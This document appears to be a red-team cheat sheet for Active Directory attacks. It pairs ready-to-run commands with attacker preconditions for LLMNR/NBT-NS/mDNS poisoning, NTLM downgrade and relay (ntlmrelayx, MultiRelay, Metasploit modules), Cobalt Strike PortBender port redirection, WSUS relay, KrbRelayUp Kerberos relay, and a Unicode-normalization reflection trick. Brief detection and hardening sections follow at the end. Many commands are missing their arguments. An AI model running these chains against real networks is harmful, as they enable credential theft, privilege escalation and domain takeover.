## Local Name Resolution Poisoning (LLMNR / NBT-NS / mDNS)

**When to use:** Windows or Linux hosts on your segment fall back to LLMNR/NBT-NS/mDNS after DNS failure and accept unauthenticated answers. Use it to capture NetNTLM challenge/response hashes or impersonate SMB. Preconditions: same L2 segment (or multicast-reachable), no egress filtering, the tool host must be able to answer multicast/broadcast queries.

1. Confirm the client actually asks. Windows resolves via DNS → LBT → NBT-NS (and mDNS on Apple/Linux hosts).
2. Identify the interface to answer on.
3. Start the poisoner with default settings:
```
responder -I
```
4. For broader probing (side effects: it will answer more query types and may disrupt clients):
```
responder -I -P -r -v
```
5. Read captured hashes on screen; full logs land in `/usr/share/responder/logs`.
6. Both IPv4 and IPv6 are supported.

| Protocol | Transport | Note |
|---|---|---|
| LLMNR | link-local multicast | UDP 5355 |
| mDNS | link-local multicast | UDP 5353 |
| NBT-NS | broadcast or unicast NBNS | UDP 137, name query node status |

### Downgrading captured challenges

**When to use:** You captured NetNTLMv2 and cracking is slow. Requires clients that still allow NetNTLMv1 or ESS negotiation, and the responder instance must be able to force the downgrade.

```
responder -I --lm --disable-ess
```

### NetBIOS name redirection + auth proxy

**When to use:** You want NetBIOS name queries answered with your IP and to relay the resulting authentication onward.

```
responder.py -I -Pv
```

### Service impersonation scope

**When to use:** You want to impersonate SMB/other services rather than just harvest hashes.

- Responders match on query type and answer selectively, mainly SMB.
- Configure behavior in `/etc/responder/Responder.conf` (pre-installed in Kali).
- A Windows build exists for hosts that cannot run the Python version.

## WPAD Proxy Auto-Discovery

**When to use:** A browser or WinHTTP client on the segment tries to auto-configure a proxy and the fallback to local name resolution can be poisoned. Note: PAC URL discovery comes from DHCP option 252 or DNS; there is no separate universal WPAD discovery step — the local-resolution fallback depends on the client resolver config.

```
responder -I --wpad
```

## Dementor (Multicast Poisoning + Rogue Services)

**When to use:** You want finer-grained control than Responder, rogue service hosting (including CUPS RCE), and fixes for capture issues Responder has on certain protocols. Default config file: `Dementor.toml`.

1. Run with defaults:
```
Dementor -I
```
2. Run in analysis-only mode (no poisoning):
```
Dementor -I -A
```
3. Force automatic NTLM session downgrade by disabling ESS:
```
Dementor -I -O NTLM.ExtendedSessionSecurity=Off
```
4. Run with a custom config:
```
Dementor -I --config
```

## DHCP Response Poisoning

**When to use:** You want to persist a victim onto attacker-controlled routing (option 3 / gateway) instead of doing visible ARP poisoning. Preconditions: exact knowledge of the target network's DHCP scope, lease times, and correct subnet mask — otherwise you will black-hole the victim's traffic.

```
./Responder.py -I eth0 -Pdv
```

Captures NTLMv1/v2 hashes as the client re-authenticates to the poisoned gateway; handle the traffic carefully to avoid an outage.

## UNC Lures (Coercion Without Spoofing)

**When to use:** You already have a writable SMB share that victims browse, and you want to force outbound SMB without any poisoning. Preconditions: valid user credentials/UNC path on a share the victim actually maps or browses.

1. Generate lure files (SCF, LNK, library-ms, desktop.ini, Office macro) with `ntlm_theft`.
2. Plant them on the writable share.
3. Let the victim browse the share; Explorer triggers the outbound UNC auth.
4. Catch that authentication with Responder running on your relay host.
5. Crack the captured NetNTLMv2.

## Inveigh (Windows Multicast/MITM Spoofing)

**When to use:** You need a Windows-native spoofing/MITM tool; Inveigh is a PowerShell script turned C# binary, functionally similar to Responder. Two versions: Inveigh and InveighZero. Preconditions: Windows host, administrative rights for the raw socket / firewall changes.

```
Invoke-Inveigh -NBNS Y -ConsoleOutput Y -FileOutput Y
```

```
Inveigh.exe
```

## NTLM Relay — Preconditions and Targets

**When to use:** You hold a captured NTLM challenge/response and want to authenticate to another service as that principal.

Preconditions checklist:

1. Relay grants a session, not a shell. SMB command execution additionally needs suitable admin rights for that principal on the target.
2. Required SMB signing normally blocks relay — but it is not absolute on hosts that allow cross-user SMB session re-authentication.
3. Check the **inbound** signing requirement of the destination server rather than assuming a universal default.
4. Other target services have different authorization and channel-protection checks (LDAP signing/EPA, MSSQL EPA, RPC auth).

| OS / edition | SMB signing default |
|---|---|
| Windows 11 24H2 Pro / Enterprise / Education | inbound + outbound required |
| Windows Server 2025 | outbound required, inbound not |
| Windows 11 24H2 Home | neither required |

Policy can override these defaults. For LDAP/LDAPS targets, evaluate LDAP signing and channel binding separately.

### Relaying to SMB

**When to use:** Inbound SMB signing is not enforced on the target.

```
ntlmrelayx.py -t smb:// -smb2support -socks --keep-relaying
```

### Relaying to LDAPS

**When to use:** You need LDAP write access (e.g. RBCD) and LDAP signing is off or EPA is not enforced.

```
ntlmrelayx.py -t ldaps:// -smb2support -socks --keep-relaying
```

### Relaying to AD CS Web Enrollment (ESC8)

**When to use:** You want to mint a certificate for the relayed principal, then authenticate via Schannel/PKINIT. HTTP endpoint must be the web enrollment interface.

```
ntlmrelayx.py --http-port 8530 -t http:// /certsrv/certfnsh.asp --adcs --no-http-server
```

### Relaying to MSSQL

**When to use:** The MSSQL service is reachable and EPA is not enforced.

```
ntlmrelayx.py -t mssql:// -socks --keep-relaying
```

### Relaying to HTTP

**When to use:** Target is an HTTP service that accepts NTLM.

```
ntlmrelayx.py -t http:// -socks --keep-relaying --http-port 8080
```

### PortBender: redirect 445 when direct access is impossible

**When to use:** You have local admin on a foothold (needed to load the WinDivert driver) and need inbound SMB on a different port through the beacon.

1. In Cobalt Strike: `Script Manager -> Load (Select PortBender.cna)`
2. Upload and load the driver, then redirect:
```
beacon> cd C:\Windows\system32\drivers
beacon> upload C:\PortBender\WinDivert64.sys
beacon> PortBender redirect 445 8445
beacon> rportfwd 8445 127.0.0.1 445
beacon> socks 1080
```
3. Tear down:
```
beacon> jobs
beacon> jobkill 0
beacon> rportfwd stop 8445
beacon> socks stop
```

### MultiRelay (Responder suite)

**When to use:** You want to relay specific users or all captured users, execute commands, or dump hashes through SOCKS. Run from `/usr/share/responder/tools`.

```
python MultiRelay.py -t -u ALL
python MultiRelay.py -t -u ALL -c whoami
python MultiRelay.py -t -u ALL -d
```

Route through proxychains when the relay target is not directly reachable.

### Other relay tooling

| Tool | Role | Notes |
|---|---|---|
| `ntlmrelayx.py` (Impacket) | Main relay engine | HTTP listener restored in Impacket PR #2034 (orig. #913) |
| `smbrelayx` | Python SMB relay + exec/backdoor | Legacy |
| Metasploit relay modules | Session-oriented HTTP→SMB/LDAP relay | Requires MSFramework 6.5+ |
| MultiRelay | Relay/hashdump via Responder | Use with `-socks` from ntlmrelayx |

## RelayKing — Relayable Target Discovery

**When to use:** You need to know where NTLM relay actually works before relaying, and want a ready-to-use list for `ntlmrelayx.py -tf`. Checks SMB signing/signature level, channel binding, HTTP/HTTPS/MSSQL/LDAP/LDAPS EPA/CBT, and RPC auth; flags coercion/reflection helpers (PetitPotam, PrinterBug, DFSCoerce, WebClient/WebDAV, NTLMv1, CVE-2025-33073).

Preconditions / caveats:

- Credentials improve reliability for HTTPS/LDAPS CBT and MSSQL EPA checks; SMB signing/signature level is probed unauthenticated.
- Cross-protocol pathing uses confirmed Net-NTLMv1 findings (`--ntlmv1` / `--ntlmv1-all`); severity is ranked per path.
- `--gen-relay-list` writes a grep-friendly list for `ntlmrelayx.py -tf` to avoid trial-and-error.
- `--coerce-all`, `--ntlmv1-all` (RemoteRegistry), and `--audit` (domain-wide LDAP host pull) are noisy: many logons and remote accesses.
- `--proto-portscan` skips closed ports to speed sweeps; `--krb-dc-only` helps when DCs block NTLM but other services accept it.

1. Authenticated multi-protocol audit plus relay-list generation:
```
python3 relayking.py -u lowpriv -p 'P@ssw0rd!' -d lab.local --dc-ip 10.0.0.10 \
--audit --protocols smb,ldap,ldaps,mssql,http,https --proto-portscan --ntlmv1 \
--threads 10 -vv -o plaintext,json --output-file relayking-scan --gen-relay-list relaytargets.txt
```
2. Unauthenticated CIDR sweep:
```
python3 relayking.py --null-auth --protocols smb,ldap,http --proto-portscan -o plaintext 10.10.0.0/24
```

## WSUS HTTP (8530) Relay — ESC8

**When to use:** Clients check in to a WSUS server over plain HTTP, so NTLM authentications appear as normal update traffic and can be relayed to LDAP/LDAPS/SMB or AD CS HTTP endpoints without cracking hashes. Machine-account (`HOST$`) authentications are common.

Preconditions: WSUS HTTP (8530) enabled; you are on the same L2 segment or can poison name resolution; for HTTPS (8531) you need a certificate the clients trust, otherwise interception is pointless.

1. Enumerate WSUS configuration.
   - Registry/GPO keys under `HKLM\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate` and `...\WindowsUpdate\AU`:
     - `WUServer` (e.g. `http://wsus.domain.local:8530`)
     - `WUStatusServer` (reporting URL)
     - `UseWUServer` (1 = WSUS, 0 = Microsoft Update)
     - `DetectionFrequencyEnabled`, `DetectionFrequency` (hours)
   - Client SOAP endpoints over HTTP: `/ClientWebService/client.asmx` (approvals), `/ReportingWebService/reportingwebservice.asmx` (status).
   - Default ports: 8530/tcp HTTP, 8531/tcp HTTPS.
2. Discover listeners:
```
nmap -sSVC -Pn --open -p 8530,8531 -iL
```
3. Observe live HTTP check-ins with `wsusniff.py` over an L2 MITM (HTTP only unless you can make clients trust your TLS cert).
4. Pull WSUS keys from SYSVOL GPOs: MANSPIDER + regpol; `wsuspider.sh` summarises `WUServer`/`WUStatusServer`/`UseWUServer`.
5. Query endpoints at scale (NetExec) or locally:
```
nxc smb -u -p -M reg-query -o PATH="HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate" KEY="WUServer"
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate
```
6. Position for MITM so the client resolves the WSUS server to you (ARP/DNS poisoning, Bettercap, mitm6):
```
arpspoof -i -t
```
7. Optionally redirect the WSUS port to your listener:
```
iptables -t nat -A PREROUTING -p tcp --dport 8530 -j REDIRECT --to-ports 8530
iptables -t nat -L PREROUTING --line-numbers
```
8. Start the HTTP relay listener (Impacket HTTP listener support required):
```
ntlmrelayx.py -t ldap:// -smb2support -socks --keep-relaying --http-port 8530
```
9. Trigger a client check-in:
```
wuauclt.exe /detectnow
```
   Or use the Windows Update UI ("Check for updates").
10. Use the authenticated SOCKS sessions (`-socks`) or the direct relay result for post-exploitation (LDAP writes, SMB ops, AD CS issuance).

Note: WSUS is deprecated but still widely deployed; HTTP on 8530 remains common.

## Metasploit 6.5 HTTP Relay Modules

**When to use:** You want the whole relay workflow inside Metasploit. Requires Metasploit Framework 6.5 or later.

- `auxiliary/server/relay/http_to_smb` — HTTP listener, requests NTLM auth, relays to configured `RHOSTS` over SMB (`RPORT` default 445), opens an interactive SMB session.
- `auxiliary/server/relay/http_to_ldap` — same for LDAP (`RPORT` default 389), interactive LDAP session. Current logic relays **only NTLMv1** to LDAP because the NTLMv2 MIC breaks the relay, so the target must still emit NTLMv1.

1. SMB relay:
```
msf6 > features set smb_session_type true
msf6 > use auxiliary/server/relay/http_to_smb
msf6 auxiliary(http_to_smb) > set RHOSTS 10.0.0.25
msf6 auxiliary(http_to_smb) > run
msf6 > sessions -u
```
2. LDAP relay:
```
msf6 > features set ldap_session_type true
msf6 > use auxiliary/server/relay/http_to_ldap
msf6 auxiliary(http_to_ldap) > set RHOSTS 10.0.0.10
msf6 auxiliary(http_to_ldap) > run
```
3. Use the session interactively afterwards: `admin/ldap/rbcd` modules, LDAP queries, or `sessions -u` from SMB to attempt a PsExec/Meterpreter upgrade.

### ntlm_relay_2_self (local workstation LPE)

**When to use:** You already hold a Meterpreter session on a domain-joined workstation and want an automated relay-to-self SYSTEM escalation.

Prerequisites:

- Meterpreter session on the workstation.
- Interactive/RDP token carrying the LOCAL SID `S-1-2-0` (needed for the ETW WebClient trigger).
- A reachable DC over LDAP.
- Metasploit DB enabled.
- The victim must still be permitted to send NTLMv1 (`LmCompatibilityLevel`).

Chain (automated): bind an HTTP relay listener on the victim → start WebClient via an ETW service trigger → coerce machine-account auth over WebDAV using EFS Win32 APIs such as `OpenEncryptedFileRawW` → relay that auth to LDAP → write Shadow Credentials (`msDS-KeyCredentialLink`) and/or self-RBCD → request a Kerberos ticket with PKINIT + S4U2Proxy → optionally psexec back as SYSTEM.

```
msf6 > use exploit/windows/local/ntlm_relay_2_self
msf6 exploit(ntlm_relay_2_self) > set SESSION
msf6 exploit(ntlm_relay_2_self) > set RHOSTS
msf6 exploit(ntlm_relay_2_self) > set DOMAIN lab.local
msf6 exploit(ntlm_relay_2_self) > set RUN_PSEXEC true
msf6 exploit(ntlm_relay_2_self) > run
```

Scope note: the LDAP write happens as the **machine account**; the end goal is Administrator/SYSTEM on the original workstation, not code execution on the DC.

## Kerberos Relay (SPN cross-service ticket reuse)

**When to use:** Two SPNs (e.g. `CIFS/host` and `LDAP/host`) sit on the same `$` machine account, so a service ticket encrypted under the machine's NT hash can be replayed at the second service even though the service classes differ. The SPN string is not part of the signature, and Windows rarely checks that the ticket's sname matches the service being contacted.

| Token | Purpose | Relay relevance |
|---|---|---|
| TGT / AS-REQ ↔ REP | Proves the user to the KDC | untouched |
| Service ticket / TGS-REQ ↔ REP | Bound to one SPN; encrypted with the SPN owner's key | interchangeable if SPNs share an account |
| AP-REQ | Client sends TGS to the service | the ticket you steal and replay |

Preconditions to relay:

1. Shared key — source and target SPNs belong to the same computer account (default on Windows servers).
2. No channel protection — SMB/LDAP signing off, EPA off for HTTP/LDAPS.
3. You can intercept or coerce authentication: LLMNR/NBNS poison, DNS spoof, PetitPotam/DFSCoerce RPC, fake AuthIP, rogue DCOM.
4. Ticket not already used — win the race before the real packet arrives, or block it; otherwise the service replay cache fires Event 4649.
5. You can MITM: DNSAdmins rights to edit DNS, or write access to the victim HOST file.

The hop is limited to the same host. Targeting an LDAP-writable protocol lets you chain to RBCD or AD CS enrollment and obtain `NT AUTHORITY\SYSTEM` in one shot.

### Kerberos relay workflow (KrbRelayUp)

**When to use:** Full chain from stolen AP-REQ to SYSTEM on a domain controller.

1. Recon hosts whose HTTP/LDAP/CIFS SPNs share a machine account:
```
Get-ADComputer -Filter * -Properties servicePrincipalName |
Where-Object {$_.servicePrincipalName -match '(HTTP|LDAP|CIFS)'} |
Select Name,servicePrincipalName
```
2. Start the relay listener and run the one-click RBCD path:
```
.\KrbRelayUp.exe relay --spn "ldap/DC01.lab.local" --method rbcd --clsid 90f18417-f0f1-484e-9d3c-59dceee5dbd8
```
3. Coerce Kerberos auth to the DC over SMB:
```
.\dfscoerce.exe --target \\DC01.lab.local --listener 10.0.0.50
```
   DFSCoerce makes the DC send a Kerberos `CIFS/DC01` ticket to you.
4. KrbRelay extracts the GSS blob from SMB, repackages it into an LDAP bind, forwards to `ldap://DC01` — the bind succeeds because the same key decrypts it.
5. Manual equivalent of the LDAP → RBCD → SYSTEM chain:
```
New-MachineAccount -Name "FAKE01" -Password "P@ss123"
KrbRelay.exe -spn ldap/DC01 -rbcd FAKE01_SID
Rubeus s4u /user:FAKE01$ /rc4: /impersonateuser:administrator /msdsspn:HOST/DC01 /ptt
SCMUACBypass.exe
```

### Unicode-normalization Kerberos reflection (2025–2026)

**When to use:** Standard SMB reflection mitigations block the classic path; this primitive bypasses them by abusing inconsistent Unicode normalization across Windows DNS, Kerberos/SPN lookup, and SMB ticket acceptance.

Preconditions: the ability to register AD-integrated DNS records and to coerce machine authentication (PetitPotam, DFSCoerce).

The crafted target name must be:

- Different enough from the victim hostname/FQDN that DnsCache does not treat it as "self" (so a DNS query is emitted).
- Equivalent enough during DC-side SPN lookup that the TGS request resolves to the real machine account SPN.

Technique: a Unicode hostname lookalike (replacing a letter so `CompareStringW(..., NORM_IGNORECASE)` no longer matches client-side) combined with Unicode dot equivalents in the FQDN, so the DC-side SPN search key still collides with the victim FQDN SPN set.

Why it works:

- DnsCache self-name checks use `CompareStringW` with only `NORM_IGNORECASE`.
- SPN lookups depend on ESE/NTDS search keys derived from `LCMapStringEx(..., 0x31403)` (`LCMAP_SORTKEY`, `NORM_IGNORECASE`, `NORM_IGNOREKANATYPE`, `NORM_IGNORENONSPACE`, `NORM_IGNOREWIDTH`, `SORT_STRINGSORT`).
- SMB accepts the relayed AP-REQ as long as the ticket decrypts under the same machine account key and local-auth checks pass.

Practical constraints:

- A pure hostname variant tends to fail: LDAP/DNS uniqueness checks hit the same normalized collision and reject the record.
- Workaround: register a crafted FQDN whose DNS label passes uniqueness checks but whose constructed SPN still collides with the victim machine SPNs.
- Some relay tooling needs a patch to stop enforcing strict ASCII/hostname equality on the relayed target name, since the ticket sname can contain Unicode.

Representative chain:
```
# 1. Register crafted ADIDNS record pointing to attacker
dnstool.py -u 'DOMAIN\\user' -p 'Passw0rd!' -r ' ' -d

# 2. Coerce machine auth to the crafted name
PetitPotam.py -u user -p 'Passw0rd!' ' '

# 3. Relay the Kerberos AP-REQ
krbrelayx.py -t smb:// -c whoami
```

### Additional relay vectors

| Vector | Trick | Why it matters |
|---|---|---|
| AuthIP / IPSec | Fake server sends a GSS-ID payload with any SPN; client builds an AP-REQ directly to you | Works across subnets; machine creds by default |
| DCOM / MSRPC | Malicious OXID resolver forces client to auth to an arbitrary SPN and port | Pure local privesc; sidesteps firewall |
| AD CS Web Enroll | Relay machine ticket to HTTP/CA, get a cert, then PKINIT to mint TGTs | Bypasses LDAP signing defenses |
| Shadow Credentials | Write `msDS-KeyCredentialLink`, then PKINIT with a forged key pair | No computer account creation needed |

## Troubleshooting

| Symptom | Meaning | Fix |
|---|---|---|
| `KRB_AP_ERR_MODIFIED` | Ticket key ≠ target key | Wrong host/SPN |
| `KRB_AP_ERR_SKEW` | Clock offset > 5 min | Sync time (`w32tm`) |
| LDAP bind fails | Signing enforced | Use the AD CS path or disable signing |
| Event 4649 spam | Service saw a duplicate Authenticator | Block or race the original packet |

## Detection

- Event 4769 surge for `CIFS/`, `HTTP/`, `LDAP/` from the same source within seconds.
- Event 4649 on the service = replay detected.
- Kerberos logon from `127.0.0.1` (relay to local SCM) — map with the Sigma rule in the KrbRelayUp docs.
- Alert on writes to `msDS-AllowedToActOnBehalfOfOtherIdentity` and `msDS-KeyCredentialLink`.

## Hardening

- Enforce LDAP & SMB signing plus EPA on every server.
- Split SPNs so HTTP does not share an account with CIFS/LDAP.
- Patch coercion vectors (PetitPotam — KB5005413, DFS, AuthIP).
- Set `ms-DS-MachineAccountQuota = 0` to stop rogue computer joins.
- Alert on Event 4649 and unexpected loopback Kerberos logons.
